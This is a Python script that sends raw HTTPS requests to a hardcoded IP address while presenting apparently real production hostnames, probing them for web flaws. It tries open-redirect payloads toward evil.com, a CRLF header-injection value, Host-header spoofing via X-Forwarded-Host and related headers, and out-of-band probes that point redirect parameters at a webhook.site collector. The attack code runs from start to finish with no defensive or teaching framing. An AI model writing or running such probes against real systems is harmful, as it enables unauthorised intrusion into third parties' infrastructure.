import socket, ssl, time

IP = '52.48.213.89'
RX = 'xexec-redirects.production.core.rg-cdn.net'
WH = 'https://webhook.site/1288e1ce-ace9-4337-b505-42cd08716153'

def raw(ip, sni, reqline, hosthdr, hdrs='', t=5.0, mx=2000):
    try:
        s = socket.create_connection((ip, 443), timeout=t); s.settimeout(t)
        cs = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cs.check_hostname = False; cs.verify_mode = ssl.CERT_NONE
        s = cs.wrap_socket(s, server_hostname=sni)
        s.sendall(('%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n%sConnection: close\r\n\r\n' % (reqline, hosthdr, hdrs)).encode('latin1'))
        d = b''
        while len(d) < mx:
            try: x = s.recv(4096)
            except Exception: break
            if not x: break
            d += x
        s.close()
        head, _, body = d.partition(b'\r\n\r\n')
        return head.decode('latin1', 'replace'), body, time.time()
    except Exception as e:
        return 'ERR %s' % type(e).__name__, b'', time.time()

def loc(h):
    for l in h.split('\r\n'):
        if l.lower().startswith('location:'):
            return l.split(':', 1)[1].strip()
    return ''

print('== LOCATION weird paths (xexec.com)')
for p in ['/%5c%5cevil.com', '/\\evil.com', '/%09/evil.com', '/%5c/evil.com', '/.%2e/evil.com',
          '/%2e%2e/evil.com', '/?a=%0d%0aX-Inj:1', '/?x=https://evil.com']:
    h, b, _ = raw(IP, 'xexec.com', 'GET ' + p, 'xexec.com')
    print('L', p[:34], '=>', h.split('\r\n')[0][:24], '| LOC=', loc(h)[:110])

print('== ABSOLUTE-FORM')
for rl in ['GET http://evil.com/xyz', 'GET https://xexec.com/abc', 'GET //evil.com/x']:
    h, b, _ = raw(IP, 'xexec.com', rl, 'xexec.com')
    print('AF', rl[:30], '=>', h.split('\r\n')[0][:30], '| LOC=', loc(h)[:90], 'len=%d' % len(b))

print('== X-Forwarded-Host on rx host')
XF = ['X-Forwarded-Host: xexec.com', 'X-Forwarded-Server: xexec.com', 'X-Original-Host: xexec.com',
      'X-Forwarded-Proto: https', 'X-Host: xexec.com']
for x in XF:
    h, b, _ = raw(IP, RX, 'GET /', RX, hdrs=x + '\r\n')
    print('XF', x[:30], '=>', h.split('\r\n')[0][:26], '| LOC=', loc(h)[:80], 'len=%d' % len(b))

print('== ACCEPT variants on rx')
for x in ['Accept: application/json\r\n', 'X-Requested-With: XMLHttpRequest\r\n']:
    h, b, _ = raw(IP, RX, 'GET /', RX, hdrs=x)
    print('AC', x[:20], '=>', h.split('\r\n')[0][:30], 'len=%d' % len(b), repr(b[:80]))

print('== OOB fire (webhook.site, protocol-relative so ALB allows)')
T='1288e1ce-ace9-4337-b505-42cd08716153'
k=0
for host in [RX, 'xexec.com']:
    for pn in ['url', 'target', 'redirect', 'next', 'returnUrl', 'u']:
        k += 1
        q = '/?%s=//webhook.site/%s?t=oob%s%d' % (pn, T, pn, k)
        h, b, _ = raw(IP, host, 'GET ' + q, host)
        print('O', host[:10], q[:44], '=>', h.split('\r\n')[0][:26])
print('DONE-OOB')
print('== HEAD xexec.com / (path in location?)')
h, b, _ = raw(IP, 'xexec.com', 'GET /uk/foo?q=1', 'xexec.com')
print('XQ', h.split('\r\n')[0][:26], '| LOC=', loc(h)[:110])
print('DONE')
